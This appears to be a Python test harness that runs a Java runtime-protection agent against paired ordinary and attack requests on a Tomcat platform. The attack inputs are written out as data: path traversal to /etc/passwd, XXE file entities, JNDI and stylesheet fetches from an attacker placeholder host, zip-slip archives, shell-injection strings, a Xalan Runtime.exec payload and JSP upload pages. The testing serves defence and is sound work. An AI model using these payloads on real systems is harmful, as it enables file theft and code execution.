"""Take the ways into the platform that the rule cases do not take, with ordinary requests and with attacks.

The rule cases read a file with FileInputStream; a program may open a channel, walk a tree, unpack an archive, start a
pipeline, search a directory or read a stylesheet. Each has a hook that has to be there on this version of Java.
"""
import argparse
import io
import os
from pathlib import Path
import sys
import tempfile
import zipfile

COMMON = Path(__file__).resolve().parent.parent / "common"
sys.path.insert(0, str(COMMON))
from operations import Case, check, compile_java  # noqa: E402

WINDOWS = os.name == "nt"
CLIMB = "../" * 16
PRIVATE, PRIVATE_SHOWS = ("Windows/win.ini", "fonts") if WINDOWS else ("etc/passwd", "root:")
PRIVATE_DIRECTORY, DIRECTORY_SHOWS = ("Windows", "win.ini") if WINDOWS else ("etc", "passwd")
PAGE = "<% out.print(6 * 7); %>"
FILES = {
    "data/report.txt": b"weekly report\n",
    "data/plan.txt": b"plan\n",
    "data/shop.xml": b'<!DOCTYPE shop SYSTEM "shop.dtd"><shop name="Corner"/>',
    "data/shop.dtd": b'<!ENTITY % more SYSTEM "more.dtd"> %more; <!ELEMENT shop EMPTY>',
    "data/more.dtd": b'<!ATTLIST shop name CDATA #REQUIRED currency CDATA "JPY">',
    "app/index.html": b"<p>shop</p>\n",
    "app/uploads/picture.png": b"\x89PNG <% out.print(6 * 7); %>",
    "app/uploads/old/a.txt": b"a",
    "app/uploads/old/b.txt": b"b",
}


def archive(entry: str) -> bytes:
    made = io.BytesIO()
    with zipfile.ZipFile(made, "w") as file:
        file.writestr(entry, "text")
    return made.getvalue()


def entity(address: str) -> bytes:
    return f'<!DOCTYPE order [<!ENTITY more SYSTEM "{address}">]><order>&more;</order>'.encode()


def stylesheet(value: str, more: str = "") -> bytes:
    return (f'<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform" {more}><xsl:output method="text"/>'
            f'<xsl:template match="/"><xsl:value-of select="{value}"/></xsl:template></xsl:stylesheet>').encode()


def schema(more: str) -> bytes:
    return f'<xs:schema xmlns:xs="http://www.w3.org/2001/XMLSchema">{more}<xs:element name="order" type="xs:string"/></xs:schema>'.encode()


PRIVATE_URL = "file:///" + ("C:/" if WINDOWS else "") + PRIVATE
READS = [case for way in ("RandomAccessFile", "FileChannel", "byte channel", "asynchronous channel", "lines", "copy out") for case in (
    Case(f"read a report with {way}", f"read/{way}", {"name": "report.txt"}),
    Case(f"read a private file with {way}", f"read/{way}", {"name": CLIMB + PRIVATE}, "read_private", PRIVATE_SHOWS))]
WRITES = [case for way in ("RandomAccessFile", "FileChannel", "asynchronous channel", "copy in") for case in (
    Case(f"upload a note with {way}", f"write/{way}", {"name": f"{way}.txt", "text": "see <% page %>"}),
    Case(f"upload a page with {way}", f"write/{way}", {"name": "page.jsp", "text": PAGE}, "write_runnable"))]
RELATIVE = [Case("upload a note below an open directory", "write/open directory", {"name": "open directory.txt", "text": "see <% page %>"}, windows=False),
            Case("upload a page below an open directory", "write/open directory", {"name": "page.jsp", "text": PAGE}, "write_runnable", windows=False)]
COPIES = [case for way in ("copy a file", "transfer a file") for case in (
    Case(f"{way} to a picture", f"write/{way}", {"name": f"{way}.png"}),
    Case(f"{way} to a page", f"write/{way}", {"name": "page.jsp"}, "write_runnable"))]
TITLES = [case for way in ("FileWriter", "RandomAccessFile", "FileChannel") for case in (
    Case(f"title in a page with {way}", f"title/{way}", {"title": f"Corner shop & {way}"}),
    Case(f"code in a page with {way}", f"title/{way}", {"title": PAGE}, "write_code", "done written"))]
LOOKUPS = [case for way in ("link", "bind", "search") for case in (
    Case(f"{way} of an outside directory", f"look up/{way}", {"name": "ldap://{attacker}/o=shop"}, "load_code"),)]
PARSERS = [case for way in ("SAX", "StAX") for case in (
    Case(f"document with {way}", f"parse/{way}", body=b'<!DOCTYPE order [<!ENTITY shop "corner shop">]><order>&shop; 12</order>'),
    Case(f"private file in a document with {way}", f"parse/{way}", rule="read_private", shows=PRIVATE_SHOWS, body=entity(PRIVATE_URL)))]

CASES = [
    *READS,
    Case("read an own URL", "read/own URL", {"name": "report.txt"}),
    Case("climb out of an own URL", "read/own URL", {"name": CLIMB + PRIVATE}, "read_private", PRIVATE_SHOWS),
    Case("read a private URL", "read/URL", {"url": PRIVATE_URL}, "connect_inside", PRIVATE_SHOWS),
    Case("read out of an archive elsewhere", "read/URL", {"url": "jar:http://{attacker}/a.jar!/a"}, "connect_inside"),
    Case("walk own files", "walk", {"name": "."}),
    Case("walk a private directory", "walk", {"name": CLIMB + PRIVATE_DIRECTORY}, "read_elsewhere", DIRECTORY_SHOWS),

    *WRITES, *RELATIVE, *COPIES, *TITLES,
    Case("page in an archive", "write/member of an archive", {"name": "page.jsp", "text": PAGE}),
    Case("stream of a page", "write/RandomAccessFile", {"name": "page.jsp::$DATA", "text": PAGE}, "write_runnable", windows=True),
    Case("delete an upload", "delete if it exists", {"name": "copy in.txt"}),
    Case("delete a page of the shop", "delete if it exists", {"name": "../index.html"}, "write_elsewhere"),
    Case("delete an uploaded directory", "delete an uploaded directory", {"name": "old"}),
    Case("delete the data", "delete an uploaded directory", {"name": "../../data"}, "read_elsewhere"),
    Case("unpack an archive", "unpack with ZipFile", body=archive("docs/a.txt")),
    Case("unpack out of the directory", "unpack with ZipFile", body=archive("../../app/a.txt"), rule="write_elsewhere"),

    Case("data that looks like a script", "run/argument of a script", {"word": "a; b $(c) `d` | e"}, windows=False),
    Case("word in a pipeline", "run/pipeline", {"word": "hello"}, java=(9, 99), windows=False),
    Case("command in a pipeline", "run/pipeline", {"word": "hello; id"}, "command_grammar", "uid=", java=(9, 99), windows=False),
    Case("command of its own", "run/one text", {"command": "touch pwned"}, "start_program", windows=False),
    Case("word for cmd", "run/Windows", {"word": "hello"}, windows=True),
    Case("command for cmd", "run/Windows", {"word": "hello & echo x> pwned"}, "command_grammar", windows=True),

    *LOOKUPS,
    Case("load an uploaded library", "load a library", {"name": "data/report.txt"}, "load_code", "UnsatisfiedLinkError"),

    Case("own settings", "parse/own settings", {"setting": "currency"}),
    *PARSERS,
    Case("own stylesheet", "parse/stylesheet", body=stylesheet("/order/price * 2")),
    Case("private file in a stylesheet", "parse/stylesheet", rule="read_private", shows=PRIVATE_SHOWS,
         body=b'<!DOCTYPE a [<!ENTITY more SYSTEM "' + PRIVATE_URL.encode() + b'">]>' + stylesheet("/").replace(b"<xsl:value-of", b"&more;<xsl:value-of")),
    Case("document from a stylesheet", "parse/stylesheet", rule="connect_inside", body=stylesheet("document('http://{attacker}/a.xml')")),
    Case("command in a stylesheet", "parse/stylesheet", rule="start_program", java=(8, 23), windows=False,
         body=stylesheet("rt:exec(rt:getRuntime(), 'touch pwned')", 'xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"')),
    Case("schema", "parse/schema", body=schema("")),
    Case("schema elsewhere", "parse/schema", rule="connect_inside", body=schema('<xs:include schemaLocation="http://{attacker}/a.xsd"/>')),
    Case("document with XPath", "parse/XPath", body=b"<order><price>12</price></order>"),
    Case("private file in a document with XPath", "parse/XPath", rule="read_private", shows=PRIVATE_SHOWS,
         body=entity(PRIVATE_URL).replace(b"<order>", b"<order><price>").replace(b"</order>", b"</price></order>")),
]


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("agent", type=Path)
    parser.add_argument("--server", type=Path, required=True, help="directory with the libraries of Tomcat 9")
    args = parser.parse_args()
    libraries = str(args.server.resolve(strict=True) / "*")
    with tempfile.TemporaryDirectory(prefix="platform-") as tmp:
        work = Path(tmp).resolve()
        classes = work / "classes"
        compile_java([COMMON / "OperationServer.java", Path(__file__).with_name("Platform.java")], libraries, classes)
        check(CASES, ["-cp", os.pathsep.join((str(classes), libraries)), "Platform"], args.agent.resolve(strict=True), work, FILES)


if __name__ == "__main__":
    main()
